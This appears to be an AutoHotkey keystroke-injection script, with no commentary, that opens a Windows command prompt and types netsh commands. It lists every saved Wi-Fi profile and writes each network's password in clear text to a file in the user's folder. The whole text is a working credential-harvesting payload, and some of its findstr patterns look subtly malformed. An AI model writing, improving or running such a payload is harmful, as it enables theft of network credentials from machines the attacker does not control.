Sleep, 1000
Send, #r
Sleep, 300
Send, cmd
Send, {Enter}
Sleep, 500
Send, for /f "tokens=4 delims=:" %%a in ('netsh wlan show profiles ^| findstr "Profil"') do @echo %%a >> %%userprofile%%\wifi_names.txt
Send, {Enter}
Sleep, 500
Send, for /f %%i in (%%userprofile%%\wifi_names.txt) do @echo ----- %%i >> %%userprofile%%\wifi_passwords.txt && netsh wlan show profile name="%%i" key=clear ^| findstr "SSID\|Key" >> %%userprofile%%\wifi_passwords.txt
Send, {Enter}
